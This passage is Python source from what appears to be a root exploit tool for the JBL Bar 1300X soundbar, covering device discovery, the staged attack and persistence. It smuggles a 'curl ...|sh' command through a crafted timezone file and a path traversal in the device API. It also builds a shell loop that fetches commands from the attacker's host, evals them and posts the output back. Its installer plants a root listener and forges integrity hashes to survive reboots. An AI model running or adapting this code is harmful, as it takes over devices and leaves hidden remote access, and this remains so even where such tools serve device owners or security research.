            for p in (8080, 18080, 18081, 0):
                try:
                    srv = AppServer(("0.0.0.0", p), Handler)
                    chosen = srv.server_address[1]
                    break
                except OSError:
                    continue
            if srv is None:
                fatal("Could not bind a local callback port.")
            self.internal_port = chosen
            self.redirect = True
            if not self._add_rules():
                srv.server_close()
                fatal("Could not install iptables redirect rules for port 80.")
            self.rule_stop.clear()
            self.rule_thread = threading.Thread(target=self._maint_loop, daemon=True)
            self.rule_thread.start()
        if srv is None:
            fatal("Could not start HTTP server")
        srv.state = state
        srv.verbose = self.verbose
        self.server = srv
        t = threading.Thread(target=srv.serve_forever, daemon=True)
        t.start()
        info("HTTP callback server: local port %d%s" % (
            self.internal_port, " (port 80 redirected via iptables)" if self.redirect else " (bound directly to port 80)"))

    def stop(self):
        self.rule_stop.set()
        if self.rule_thread:
            self.rule_thread.join(timeout=2)
        if self.redirect and self.ipt:
            port = str(self.internal_port)
            nat = ["-t", "nat", "-D", "PREROUTING", "-s", self.target_ip + "/32",
                   "-p", "tcp", "--dport", "80", "-j", "REDIRECT", "--to-ports", port]
            flt = ["-D", "INPUT", "-s", self.target_ip + "/32", "-p", "tcp", "--dport", port, "-j", "ACCEPT"]
            for _ in range(5):
                if self._iptables(nat) != 0:
                    break
            for _ in range(5):
                if self._iptables(flt) != 0:
                    break
        if self.server:
            try:
                self.server.shutdown()
                self.server.server_close()
            except Exception:
                pass
            self.server = None

    def update_target(self, new_ip):
        """Update the target IP, revising iptables redirect rules if in use."""
        old_ip = self.target_ip
        if not new_ip or new_ip == old_ip:
            return
        self.target_ip = new_ip
        if not (self.redirect and self.ipt and self.internal_port):
            return
        port = str(self.internal_port)
        nat = ["-t", "nat", "-D", "PREROUTING", "-s", old_ip + "/32",
               "-p", "tcp", "--dport", "80", "-j", "REDIRECT", "--to-ports", port]
        flt = ["-D", "INPUT", "-s", old_ip + "/32", "-p", "tcp", "--dport", port, "-j", "ACCEPT"]
        for _ in range(5):
            if self._iptables(nat) != 0:
                break
        for _ in range(5):
            if self._iptables(flt) != 0:
                break
        self._add_rules()


class DeviceAPI:
    def __init__(self, host, cert_path, verbose=False):
        self.host = host
        self.cert_path = cert_path
        self.verbose = verbose

    def _context(self):
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        ctx.load_cert_chain(self.cert_path)
        return ctx

    def post(self, command, value, timeout=8.0):
        body = ("command=%s&payload=%s" % (command, value)).encode()
        conn = http.client.HTTPSConnection(self.host, 443, context=self._context(), timeout=timeout)
        try:
            conn.request(
                "POST",
                "/httpapi.asp",
                body=body,
                headers={
                    "Content-Type": "application/x-www-form-urlencoded",
                    "Content-Length": str(len(body)),
                },
            )
            resp = conn.getresponse()
            data = resp.read()
            status = resp.status
        finally:
            conn.close()
        text = data.decode("utf-8", "replace")
        if status != 200:
            raise RuntimeError("HTTP %s from target for %s: %r" % (status, command, text[:300]))
        if self.verbose:
            info("API %s -> %s" % (command, text[:400]))
        try:
            return json.loads(text)
        except Exception:
            return {"raw": text}


DISCOVERY_HELP = (
    "No JBL Bar 1300 was found automatically.\n"
    "Pass --target <IP>. To find the speaker IP:\n"
    "  - Linux:   avahi-browse -rt _airplay._tcp\n"
    "  - macOS:   dns-sd -B _airplay._tcp\n"
    "  - Windows: use the JBL One app, Bonjour Browser, or your router's DHCP table\n"
    "  - The speaker advertises as 'JBL BAR 1300' / 'audiocast_<suffix>.local' on port 7000.\n"
    "You can also try a local IPv4 /24 scan for HTTPS devices:\n"
    "  python3 jbl1300x_root.py --discover --scan\n"
)


def is_admin():
    try:
        if os.name == "nt":
            import ctypes
            return bool(ctypes.windll.shell32.IsUserAnAdmin())
        return os.geteuid() == 0
    except Exception:
        return False


def primary_local_ip():
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect(("8.8.8.8", 80))
        return s.getsockname()[0]
    except Exception:
        pass
    finally:
        s.close()
    try:
        for info_row in socket.getaddrinfo(socket.gethostname(), None, socket.AF_INET):
            ip = info_row[4][0]
            if not ip.startswith("127."):
                return ip
    except Exception:
        pass
    return "127.0.0.1"


def _dns_enc_name(name):
    out = b""
    for label in name.rstrip(".").split("."):
        b = label.encode("utf-8")
        out += bytes([len(b)]) + b
    return out + b"\x00"


def _dns_read_name(data, off):
    labels = []
    jumped = False
    orig = off
    seen = set()
    while off < len(data):
        l = data[off]
        if l == 0:
            off += 1
            if not jumped:
                orig = off
            break
        if (l & 0xC0) == 0xC0:
            if off + 1 >= len(data):
                break
            ptr = ((l & 0x3F) << 8) | data[off + 1]
            if not jumped:
                orig = off + 2
                jumped = True
            if ptr in seen or ptr >= len(data):
                break
            seen.add(ptr)
            off = ptr
            continue
        off += 1
        labels.append(data[off:off + l].decode("utf-8", "replace"))
        off += l
        if off > len(data):
            break
    return ".".join(labels), (orig if jumped else off)


def _mdns_parse_packet(data):
    records = []
    if len(data) < 12:
        return records
    _tid, _flags, qd, an, ns, ar = struct.unpack(">HHHHHH", data[:12])
    off = 12
    for _ in range(qd):
        _name, off = _dns_read_name(data, off)
        off += 4
    total = an + ns + ar
    for _ in range(total):
        name, off = _dns_read_name(data, off)
        if off + 10 > len(data):
            break
        rtype, _rclass, _ttl, rdlen = struct.unpack(">HHIH", data[off:off + 10])
        off += 10
        ro = off
        off += rdlen
        if off > len(data):
            break
        if rtype == 12:  # PTR
            target, _ = _dns_read_name(data, ro)
            records.append(("PTR", name.lower(), target))
        elif rtype == 33 and rdlen >= 6:  # SRV
            _prio, _weight, port = struct.unpack(">HHH", data[ro:ro + 6])
            target, _ = _dns_read_name(data, ro + 6)
            records.append(("SRV", name.lower(), (target, port)))
        elif rtype == 16:  # TXT
            txt = {}
            p = ro
            end = ro + rdlen
            while p < end:
                l = data[p]
                p += 1
                s = data[p:p + l].decode("utf-8", "replace")
                p += l
                if "=" in s:
                    k, v = s.split("=", 1)
                    txt[k] = v
                elif s:
                    txt[s] = ""
            records.append(("TXT", name.lower(), txt))
        elif rtype == 1 and rdlen == 4:  # A
            records.append(("A", name.lower(), socket.inet_ntoa(data[ro:ro + 4])))
    return records


def _mdns_candidate_instances(pointers, srvs, txts):
    insts = set()
    for base, vals in pointers.items():
        if "_airplay._tcp.local" in base or "_raop._tcp.local" in base:
            insts.update(vals)
    for nm, txt in txts.items():
        joined = " ".join(str(k) + " " + str(v) for k, v in txt.items()).lower()
        if "jbl bar 1300" in nm or "bar 1300" in joined:
            insts.add(nm)
    for nm in srvs:
        joined = " ".join(str(k) + " " + str(v) for k, v in txts.get(nm, {}).items()).lower()
        if "jbl bar 1300" in nm or "bar 1300" in joined:
            insts.add(nm)
    out = []
    for inst in insts:
        txt = txts.get(inst.lower(), {})
        joined = " ".join(str(k) + " " + str(v) for k, v in txt.items()).lower()
        if "jbl bar 1300" in inst.lower() or "bar 1300" in joined:
            out.append(inst)
    return sorted(out)


def mdns_discover(verbose=False, timeout=3.5):
    """Discover JBL Bar 1300 speakers on the local network using pure-Python mDNS."""
    lip = primary_local_ip()
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM, socket.IPPROTO_UDP)
    try:
        s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        try:
            s.bind(("", 5353))
        except OSError as e:
            if verbose:
                info("mDNS bind :5353 failed (%r); using ephemeral port with QU bit" % (e,))
            s.bind(("", 0))
        ifaces = ["0.0.0.0"]
        if lip and not lip.startswith("127."):
            ifaces.append(lip)
        for iface in ifaces:
            try:
                mreq = struct.pack("4s4s", socket.inet_aton("224.0.0.251"), socket.inet_aton(iface))
                s.setsockopt(socket.IPPROTO_IP, socket.IP_ADD_MEMBERSHIP, mreq)
            except OSError as e:
                if verbose:
                    info("mDNS join %s failed: %r" % (iface, e))
        if lip and not lip.startswith("127."):
            try:
                s.setsockopt(socket.IPPROTO_IP, socket.IP_MULTICAST_IF, socket.inet_aton(lip))
            except OSError as e:
                if verbose:
                    info("mDNS multicast interface failed: %r" % (e,))
        try:
            s.setsockopt(socket.IPPROTO_IP, socket.IP_MULTICAST_TTL, 255)
        except OSError:
            pass

        def query(name, qtype):
            tid = secrets.randbelow(65536)
            pkt = struct.pack(">HHHHHH", tid, 0, 1, 0, 0, 0) + _dns_enc_name(name) + struct.pack(">HH", qtype, 0x8001)
            try:
                s.sendto(pkt, ("224.0.0.251", 5353))
            except OSError as e:
                if verbose:
                    info("mDNS send failed: %r" % (e,))

        pointers = {}
        srvs = {}
        txts = {}
        a_recs = {}
        t0 = time.time()
        deadline = t0 + timeout
        next_send = t0
        qnames = ["_airplay._tcp.local", "_raop._tcp.local"]
        s.settimeout(0.3)
        while time.time() < deadline:
            now = time.time()
            if now >= next_send:
                for qn in qnames:
                    query(qn, 12)
                for inst in _mdns_candidate_instances(pointers, srvs, txts):
                    host = srvs.get(inst.lower(), (None, None))[0]
                    if host and host.lower() not in a_recs:
                        query(host, 1)
                next_send = now + 1.2
            try:
                data, _addr = s.recvfrom(9000)
            except socket.timeout:
                continue
            except OSError:
                break
            for typ, name, val in _mdns_parse_packet(data):
                if typ == "PTR":
                    pointers.setdefault(name, set()).add(val)
                elif typ == "SRV":
                    srvs[name] = val
                elif typ == "TXT":
                    txts[name] = val
                elif typ == "A":
                    a_recs[name] = val
        s.close()
        results = []
        for inst in _mdns_candidate_instances(pointers, srvs, txts):
            host, port = srvs.get(inst.lower(), (None, None))
            ip = a_recs.get(host.lower()) if host else None
            if ip:
                results.append({"ip": ip, "name": inst, "host": host, "port": port})
        out = []
        seen = set()
        for r in results:
            if r["ip"] not in seen:
                seen.add(r["ip"])
                out.append(r)
        return out
    finally:
        try:
            s.close()
        except OSError:
            pass


def scan_jbl_devices(cert_path, verbose=False):
    """Optional fallback: scan the local IPv4 /24 for HTTPS devices answering as JBL bars."""
    lip = primary_local_ip()
    try:
        ip = ipaddress.IPv4Address(lip)
    except Exception:
        return []
    if ip.is_loopback or ip.is_unspecified:
        return []
    prefix = ".".join(str(ip).split(".")[:3])
    hosts = [prefix + "." + str(i) for i in range(1, 255) if prefix + "." + str(i) != str(ip)]
    results = []
    lock = threading.Lock()

    def probe(host):
        try:
            s = socket.create_connection((host, 443), timeout=0.4)
            s.close()
        except Exception:
            return
        try:
            api = DeviceAPI(host, cert_path, verbose=False)
            resp = api.post("getDeviceInfo", "{}", timeout=2.5)
            dev = resp.get("device_info") if isinstance(resp, dict) else None
            if not isinstance(dev, dict):
                return
            name = str(dev.get("name", ""))
            if "bar 1300" in name.lower() or "jbl bar" in name.lower():
                with lock:
                    results.append({"ip": host, "name": name, "firmware": str(dev.get("firmware", ""))})
        except Exception:
            return

    if verbose:
        info("Scanning %s.1-254 on TCP 443 (this can take a few seconds)..." % prefix)
    with concurrent.futures.ThreadPoolExecutor(max_workers=64) as ex:
        list(ex.map(probe, hosts))
    seen = set()
    out = []
    for r in results:
        if r["ip"] not in seen:
            seen.add(r["ip"])
            out.append(r)
    return out


class C2:
    def __init__(self, state):
        self.state = state

    def wait_proof(self, timeout):
        if not self.state.proof_event.wait(timeout):
            return None
        with self.state.lock:
            return self.state.proof

    def run(self, cmd, timeout=20.0):
        with self.state.lock:
            self.state.pending = cmd
            self.state.out = None
            self.state.out_event.clear()
        if not self.state.out_event.wait(timeout):
            raise TimeoutError("Target did not return command output within %.0fs: %r" % (timeout, cmd[:160]))
        with self.state.lock:
            return (self.state.out or b"").decode("utf-8", "replace")


def make_bootstrap(host_ip):
    return (
        "#!/bin/sh\n"
        "rm -f /run/.jbl1300x_stop\n"
        "( while true; do\n"
        "    [ -f /run/.jbl1300x_stop ] && break\n"
        "    c=$(/usr/bin/curl -s --max-time 5 http://" + host_ip + "/cmd 2>/dev/null)\n"
        "    if [ -n \"$c\" ]; then\n"
        "      eval \"$c\" > /run/.jbl1300x_out 2>&1\n"
        "      /usr/bin/curl -s --max-time 10 --data-binary @/run/.jbl1300x_out http://" + host_ip + "/out >/dev/null 2>&1\n"
        "    fi\n"
        "    sleep 1\n"
        "  done ) >/dev/null 2>&1 &\n"
        "{ id; uname -a; cat /proc/uptime; } > /run/.jbl1300x_proof 2>&1\n"
        "/usr/bin/curl -s --max-time 5 --data-binary @/run/.jbl1300x_proof http://" + host_ip + "/proof >/dev/null 2>&1\n"
    )


def make_installer(host_ip, token, port):
    return (
        "#!/bin/sh\n"
        "PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin; export PATH\n"
        "BASE=/data/.jbl_persist\n"
        "PM=/data/product_group/sys_mirror/etc/pm.sh\n"
        "MD5=/data/product_group/sys_mirror/std_sys_mirror.md5\n"
        "URL=http://" + host_ip + "/f\n"
        "mkdir -p \"$BASE/backup\" || exit 1\n"
        "curl -s --max-time 15 \"$URL/jbl_rootd\" -o \"$BASE/jbl_rootd.new\" || exit 1\n"
        "curl -s --max-time 15 \"$URL/agent.sh\" -o \"$BASE/agent.sh.new\" || exit 1\n"
        "if [ ! -s \"$BASE/jbl_rootd.new\" ] || [ ! -s \"$BASE/agent.sh.new\" ]; then echo DL_FAIL; exit 1; fi\n"
        "chmod 755 \"$BASE/jbl_rootd.new\" \"$BASE/agent.sh.new\"\n"
        "mv -f \"$BASE/jbl_rootd.new\" \"$BASE/jbl_rootd\"\n"
        "mv -f \"$BASE/agent.sh.new\" \"$BASE/agent.sh\"\n"
        "printf '%s\\n' '" + token + "' > \"$BASE/token\"\n"
        "printf '%s\\n' '" + str(port) + "' > \"$BASE/port\"\n"
        "chmod 600 \"$BASE/token\"\n"
        "chmod 644 \"$BASE/port\"\n"
        "if [ -f \"$PM\" ]; then\n"
        "  [ -f \"$BASE/backup/pm.sh.orig\" ] || cp -a \"$PM\" \"$BASE/backup/pm.sh.orig\"\n"
        "  if [ -f \"$MD5\" ] && [ ! -f \"$BASE/backup/std_sys_mirror.md5.orig\" ]; then cp -a \"$MD5\" \"$BASE/backup/std_sys_mirror.md5.orig\"; fi\n"
        "  if ! grep -q 'jbl_persist/agent.sh' \"$PM\"; then\n"
        "    printf '\\n[ -x /data/.jbl_persist/agent.sh ] && /data/.jbl_persist/agent.sh >/dev/null 2>&1 &\\n' >> \"$PM\"\n"
        "  fi\n"
        "  set -- $(md5sum \"$PM\")\n"
        "  NEWHASH=$1\n"
        "  if [ -n \"$NEWHASH\" ] && [ -f \"$MD5\" ]; then\n"
        "    cp -f \"$MD5\" /run/.jbl1300x_md5tmp 2>/dev/null || cat \"$MD5\" > /run/.jbl1300x_md5tmp\n"
        "    while IFS= read -r line; do\n"
        "      case \"$line\" in\n"
        "        *sys_mirror/etc/pm.sh) printf '%s  /data/product_group/sys_mirror/etc/pm.sh\\n' \"$NEWHASH\" ;;\n"
        "        *) printf '%s\\n' \"$line\" ;;\n"
        "      esac\n"
        "    done < /run/.jbl1300x_md5tmp > \"$MD5\"\n"
        "    rm -f /run/.jbl1300x_md5tmp\n"
        "    grep -q 'sys_mirror/etc/pm.sh' \"$MD5\" || printf '%s  /data/product_group/sys_mirror/etc/pm.sh\\n' \"$NEWHASH\" >> \"$MD5\"\n"
        "  fi\n"
        "else\n"
        "  echo NO_PM_SH\n"
        "fi\n"
        "pkill -f '/data/.jbl_persist/agent.sh' 2>/dev/null\n"
        "killall jbl_rootd 2>/dev/null\n"
        "rm -rf /run/.jbl_agent.lock\n"
        "sleep 1\n"
        "if [ -x /etc/pm.sh ]; then /etc/pm.sh 0 >/dev/null 2>&1; fi\n"
        "sleep 2\n"
        "sync\n"
        "echo INSTALL_DONE\n"
        "netstat -ltn 2>/dev/null | grep ':" + str(port) + " '\n"
    )


def recv_ok_and_shell(host, port, token, command, timeout=5.0):
    s = socket.create_connection((host, port), timeout=timeout)
    try:
        s.settimeout(timeout)
        s.sendall((token + "\n").encode())
        data = b""
        while b"\n" not in data and len(data) < 64:
            chunk = s.recv(64)
            if not chunk:
                break
            data += chunk
        if b"OK" not in data:
            return False, data.decode("utf-8", "replace")
        s.sendall((command + "\nexit\n").encode())
        out = b""
        while True:
            try:
                chunk = s.recv(4096)
            except socket.timeout:
                break
            if not chunk:
                break
            out += chunk
        return True, out.decode("utf-8", "replace")
    finally:
        s.close()


def test_listener(host, port, token, wait=10.0):
    deadline = time.time() + wait
    last_err = None
    while time.time() < deadline:
        try:
            return recv_ok_and_shell(host, port, token, "id; echo PERSISTENCE_OK; cat /proc/uptime", timeout=3.0)
        except Exception as e:
            last_err = e
            time.sleep(0.7)
    return False, "listener unreachable: %r" % (last_err,)


def tcp_open(host, port, timeout=1.0):
    try:
        s = socket.create_connection((host, port), timeout=timeout)
        s.close()
        return True
    except Exception:
        return False


def wait_api_ready(api, timeout=45.0):
    deadline = time.time() + timeout
    last = None
    while time.time() < deadline:
        try:
            resp = api.post("getDeviceInfo", "{}", timeout=5.0)
            dev = resp.get("device_info") if isinstance(resp, dict) else None
            if isinstance(dev, dict):
                return resp
            last = resp
        except Exception as e:
            last = e
        time.sleep(1.0)
    return None


def _norm_mac(value):
    return str(value or "").strip().upper().replace("-", ":")


def device_matches(dev, identity):
    """Return True if getDeviceInfo matches the original speaker identity.

    The license UUID is temporarily overwritten during the exploit, so match on
    stable hardware fields first and only fall back to the original UUID.
    """
    if not isinstance(dev, dict) or not isinstance(identity, dict):
        return False
    if identity.get("serial"):
        serial = str(dev.get("serial_number") or "")
        if serial and serial == identity["serial"]:
            return True
    for key in ("wlan0_mac", "mac"):
        want = _norm_mac(identity.get(key))
        got = _norm_mac(dev.get(key))
        if want and got and want == got:
            return True
    if identity.get("uuid"):
        uuid = str(dev.get("uuid") or "")
        if uuid and uuid == identity["uuid"]:
            return True
    return False


def probe_jbl_at(ip, cert_path, timeout=2.5):
    """Return getDeviceInfo.device_info from ip, or None if it is not answering."""
    try:
        if not tcp_open(ip, 443, 0.8):
            return None
        api = DeviceAPI(ip, cert_path, verbose=False)
        resp = api.post("getDeviceInfo", "{}", timeout=timeout)
        dev = resp.get("device_info") if isinstance(resp, dict) else None
        return dev if isinstance(dev, dict) else None
    except Exception:
        return None


def rediscover_speaker(old_ip, identity, cert_path, timeout=180.0, verbose=False):
    """Find the speaker again after a reboot if DHCP changed its IPv4 address.

    Tries the old address first, then mDNS, then a local /24 scan fallback.
    Candidates are accepted only when their getDeviceInfo matches the original
    speaker's serial number, Wi-Fi MAC, MAC, or license UUID.
    """
    start = time.time()
    last_mdns = 0.0
    last_scan = 0.0
    last_note = 0.0
    while time.time() - start < timeout:
        dev = probe_jbl_at(old_ip, cert_path)
        if dev and device_matches(dev, identity):
            return old_ip, dev
        now = time.time()
        if now - last_mdns >= 4.0:
            last_mdns = now
            for cand in mdns_discover(verbose=False, timeout=1.5):
                ip = str(cand.get("ip") or "")
                if not ip or ip == old_ip:
                    continue
                dev = probe_jbl_at(ip, cert_path)
                if dev and device_matches(dev, identity):
                    return ip, dev
        if now - start >= 20.0 and now - last_scan >= 30.0:
            last_scan = now
            for cand in scan_jbl_devices(cert_path, verbose=False):
                ip = str(cand.get("ip") or "")
                if not ip or ip == old_ip:
                    continue
                dev = probe_jbl_at(ip, cert_path)
                if dev and device_matches(dev, identity):
                    return ip, dev
        if verbose and now - last_note >= 15.0:
            last_note = now
            info("Still waiting for the speaker to return (%.0fs elapsed; DHCP IP may have changed)..." % (now - start))
        time.sleep(1.2)
    return None, None


def wait_for_stage_reboot(host, identity, cert_path, verbose=False,
                          auto_down_wait=35.0, manual_wait=180.0, up_timeout=180.0):
    """Wait for the target to reboot after the re-armed AP2 timer, then find it again.

    A successful setAP2Reprovision arms a ~5s reboot timer in setup-wamp. If a
    subsequent setSysSetting/timezone call prevents that timer from firing,
    main() sends setAP2Reprovision once more after setSysSetting. If the
    speaker still does not restart, wait for a manual power-cycle. After the
    reboot, rediscover_speaker allows for a new DHCP address.
    Returns the speaker's (possibly new) IPv4 address.
    """
    info("Waiting for target HTTPS port 443 to go down (expected automatic reboot)...")
    start = time.time()
    down = False
    while time.time() - start < auto_down_wait:
        if not tcp_open(host, 443, 0.7):
            down = True
            break
        time.sleep(0.3)
    if not down:
        warn("No automatic reboot observed within %.0fs." % auto_down_wait)
        warn("If the speaker does not restart by itself, power-cycle it now (unplug/replug power).")
        warn("Waiting for the speaker to go offline...")
        start = time.time()
        while time.time() - start < manual_wait:
            if not tcp_open(host, 443, 0.7):
                down = True
                break
            time.sleep(0.5)
    if not down:
        fatal("Target never went offline. Power-cycle the speaker and re-run the tool.")
    info("Target is offline; waiting for it to boot back up (the DHCP IPv4 address may change)...")
    start = time.time()
    new_host, _dev = rediscover_speaker(host, identity, cert_path, timeout=up_timeout, verbose=verbose)
    if not new_host:
        fatal("Target did not come back online within %.0fs after reboot. Check its power/Wi-Fi/IP address." % up_timeout)
    if new_host != host:
        ok("Speaker returned on a new DHCP address: %s -> %s" % (host, new_host))
    else:
        info("Target HTTPS port is back up after %.1fs." % (time.time() - start))
    return new_host


def wait_for_listener_after_reboot(old_ip, identity, port, token, cert_path, verbose=False,
                                   down_timeout=25.0, up_timeout=180.0):
    """After a listener-triggered reboot, rediscover the speaker and verify the listener.

    Returns (ip, output) on success or (None, error_message).
    """
    start = time.time()
    down = False
    while time.time() - start < down_timeout:
        if not tcp_open(old_ip, port, 0.7):
            down = True
            break
        time.sleep(0.5)
    if not down:
        return None, "persistent listener port never went down; reboot may have failed"
    info("Target is rebooting; waiting for it to return...")
    new_ip, _dev = rediscover_speaker(old_ip, identity, cert_path, timeout=up_timeout, verbose=verbose)
    if not new_ip:
        return None, "speaker did not return within %.0fs after reboot" % up_timeout
    if new_ip != old_ip:
        ok("Speaker returned on a new DHCP address: %s -> %s" % (old_ip, new_ip))
    start = time.time()
    while time.time() - start < up_timeout:
        if tcp_open(new_ip, port, 1.0):
            time.sleep(1.5)
            ok_auth, out = test_listener(new_ip, port, token, wait=8.0)
            if not ok_auth:
                continue
            # Extract uptime to make sure this is a freshly booted instance.
            for line in out.splitlines():
                parts = line.strip().split()
                if parts and parts[0].replace('.', '', 1).isdigit():
                    try:
                        uptime = float(parts[0])
                        if uptime < 300.0:
                            return new_ip, out
                    except ValueError:
                        pass
            return new_ip, out
        time.sleep(0.8)
    return None, "listener did not return within %.0fs" % up_timeout


def main():
    ap = argparse.ArgumentParser(
        description="Root access procedure for JBL Bar 1300X (firmware %s). Runs on Windows, macOS, and Linux; "
                    "auto-discovers the speaker via mDNS when --target is omitted." % TESTED_FIRMWARE
    )
    ap.add_argument("--target", help="IPv4 address of the JBL Bar 1300X; omit to auto-discover via mDNS")
    ap.add_argument("--cert", help="mTLS client cert+key PEM (default: embedded generic JBL One client identity)")
    ap.add_argument("--no-persist", action="store_true", help="get root and restore state, without installing a reboot-persistent listener")
    ap.add_argument("--persist-port", type=int, default=12345, help="persistent root listener port (default 12345)")
    ap.add_argument("--persist-token", help="persistent listener token (default random)")
    ap.add_argument("--verify-reboot", action="store_true", help="reboot target after installing persistence and verify the listener returns")
    ap.add_argument("--keep-state", action="store_true", help="do not restore /data/localtime and /data/etc/license (debugging only)")
    ap.add_argument("--strict", action="store_true", help="abort if model/firmware does not match the tested JBL Bar 1300X target")
    ap.add_argument("--dry-run", action="store_true", help="check target and print generated setup details without making changes")
    ap.add_argument("--discover", action="store_true", help="discover and list JBL devices on the network, then exit without making changes")
    ap.add_argument("--scan", action="store_true", help="if mDNS discovery finds nothing, scan the local IPv4 /24 for JBL HTTPS endpoints")
    ap.add_argument("--verbose", action="store_true")
    args = ap.parse_args()

    if args.verify_reboot and args.no_persist:
        fatal("--verify-reboot requires persistence (do not combine with --no-persist)")
    if not (1 <= args.persist_port <= 65535):
        fatal("--persist-port must be 1..65535")

    tmp_cert = None
    state = AppState()
    srv_mgr = None
    try:
        if args.cert:
            if not os.path.isfile(args.cert):
                fatal("Certificate file not found: " + args.cert)
            cert_path = args.cert
        else:
            cert_bytes = base64.b64decode(CLIENT_PEM_B64)
            fd, tmp_cert = tempfile.mkstemp(prefix="jbl1300x_cert_", suffix=".pem")
            os.write(fd, cert_bytes)
            os.close(fd)
            try:
                os.chmod(tmp_cert, 0o600)
            except OSError:
                pass
            cert_path = tmp_cert

        if args.discover:
            devices = mdns_discover(verbose=args.verbose)
            if not devices and args.scan:
                info("mDNS found no device; scanning local IPv4 /24 for HTTPS devices...")
                devices = scan_jbl_devices(cert_path, verbose=args.verbose)
            if not devices:
                print(DISCOVERY_HELP, flush=True)
                return
            for d in devices:
                print("%s\t%s" % (d.get("ip", "?"), d.get("name", "JBL")))
            return

        if args.target:
            try:
                target_ip = str(ipaddress.IPv4Address(args.target))
            except Exception:
                fatal("--target must be an IPv4 address")
        else:
            info("No --target supplied; discovering JBL Bar 1300 devices via mDNS...")
            devices = mdns_discover(verbose=args.verbose)
            if not devices and args.scan:
                info("mDNS found no device; scanning local IPv4 /24 for HTTPS devices...")
                devices = scan_jbl_devices(cert_path, verbose=args.verbose)
            if not devices:
                print(DISCOVERY_HELP, flush=True)
                fatal("No JBL Bar 1300 found automatically.")
            for d in devices:
                info("Discovered: %s (%s)" % (d.get("ip", "?"), d.get("name", "?")))
            if len(devices) > 1:
                fatal("Multiple JBL devices found; re-run with --target <IP>.")
            target_ip = str(ipaddress.IPv4Address(devices[0]["ip"]))
            ok("Using discovered target: " + target_ip)

        host_ip = local_ip_for(target_ip)
        try:
            ipaddress.IPv4Address(host_ip)
        except Exception:
            fatal("Could not determine a usable local IPv4 address for target " + target_ip)
        info("Target: %s   Host IP: %s" % (target_ip, host_ip))
        if len(("'&curl\t%s|sh;#" % host_ip).encode()) > 31:
            fatal("Host IPv4 address is too long for the TZ abbreviation")

        api = DeviceAPI(target_ip, cert_path, verbose=args.verbose)

        info("Querying device via mTLS API...")
        info_resp = api.post("getDeviceInfo", "{}")
        dev = info_resp.get("device_info") if isinstance(info_resp, dict) else None
        if not isinstance(dev, dict):
            fatal("Unexpected getDeviceInfo response: %r" % (info_resp,))
        name = str(dev.get("name", ""))
        fw = str(dev.get("firmware", ""))
        orig_uuid = str(dev.get("uuid", ""))
        serial = str(dev.get("serial_number", ""))
        wlan0_mac = str(dev.get("wlan0_mac", ""))
        mac = str(dev.get("mac", ""))
        ok("Device: %s | firmware %s | serial %s | uuid %s" % (name, fw, serial, orig_uuid))
        if "BAR 1300" not in name.upper() or fw != TESTED_FIRMWARE:
            warn("This procedure was only tested on JBL Bar 1300X firmware %s; continuing cautiously." % TESTED_FIRMWARE)
            if args.strict:
                fatal("--strict specified and model/firmware did not match exactly")
        identity = {"serial": serial, "wlan0_mac": wlan0_mac, "mac": mac, "uuid": orig_uuid}

        abbr, tzfile, ap2_data = build_tzif_data(host_ip)
        info("TZ abbreviation (%d bytes): %r" % (len(abbr), abbr.decode("latin1")))
        info("Crafted TZif license size: %d bytes; DES token length: %d base64 chars" % (len(tzfile), len(ap2_data["token"])))

        if args.dry_run:
            print(json.dumps({"host_ip": host_ip, "target": target_ip,
                              "abbr": abbr.decode("latin1"), "ap2_data_bytes": len(json.dumps(ap2_data, separators=(",", ":")))}, indent=2))
            return

        if not args.no_persist:
            token = args.persist_token or secrets.token_hex(16)
            if any(c in token for c in "\r\n'\"\\ "):
                fatal("--persist-token contains unsafe characters")
            rootd_bytes = base64.b64decode(JBL_ROOTD_B64)
            state.files["jbl_rootd"] = rootd_bytes
            state.files["agent.sh"] = AGENT_SH.encode()
            state.files["install_persist.sh"] = make_installer(host_ip, token, args.persist_port).encode()
            if args.verbose:
                info("Persistent listener token: " + token)

        state.bootstrap = make_bootstrap(host_ip).encode()
        srv_mgr = ServerManager(target_ip, verbose=args.verbose)
        srv_mgr.start(state)

        # sanity-check local HTTP server
        try:
            hc = http.client.HTTPConnection("127.0.0.1", srv_mgr.internal_port, timeout=3)
            hc.request("GET", "/")
            r = hc.getresponse()
            b = r.read()
            hc.close()
            if r.status != 200 or b"jbl1300x" not in b:
                raise RuntimeError("local bootstrap check failed")
        except Exception as e:
            fatal("Local HTTP server self-test failed: %r" % (e,))

        info("Stage 1/4: setAP2Reprovision (DES-ECB write of crafted TZif to /data/etc/license)...")
        data_json = json.dumps(ap2_data, separators=(",", ":"))
        resp1 = api.post("setAP2Reprovision", data_json, timeout=10.0)
        info("setAP2Reprovision response: %r" % (resp1,))
        if isinstance(resp1, dict) and "raw" in resp1 and ("unknown command" in str(resp1).lower() or "error" in str(resp1).lower()):
            fatal("Target rejected setAP2Reprovision: %r" % (resp1,))

        info("Stage 2/4: setSysSetting relative path (symlink /data/localtime -> crafted TZif)...")
        sys_data = json.dumps({"timezone": {"name": "../../../data/etc/license", "DST": "false"}}, separators=(",", ":"))
        resp2 = api.post("setSysSetting", sys_data, timeout=10.0)
        info("setSysSetting response: %r" % (resp2,))

        info("Stage 3/4: re-arming the AP2 reboot timer after setSysSetting...")
        time.sleep(1.0)
        try:
            rearm_resp = api.post("setAP2Reprovision", data_json, timeout=10.0)
            info("setAP2Reprovision re-arm response: %r" % (rearm_resp,))
            if isinstance(rearm_resp, dict) and "raw" in rearm_resp and (
                    "unknown command" in str(rearm_resp).lower() or "error" in str(rearm_resp).lower()):
                warn("Target rejected the AP2 re-arm; relying on the earlier timer or a manual power-cycle.")
        except Exception as e:
            warn("AP2 re-arm request failed (%r); relying on the earlier timer or a manual power-cycle." % (e,))

        info("Stage 3/4: waiting for target reboot so setup-wamp re-reads the crafted TZif...")
        new_target_ip = wait_for_stage_reboot(target_ip, identity, cert_path, verbose=args.verbose)
        if new_target_ip != target_ip:
            target_ip = new_target_ip
            try:
                srv_mgr.update_target(target_ip)
            except Exception as e:
                warn("Could not update HTTP server target IP: %r" % (e,))
            api = DeviceAPI(target_ip, cert_path, verbose=args.verbose)

        info("Waiting for mTLS API to come back after reboot...")
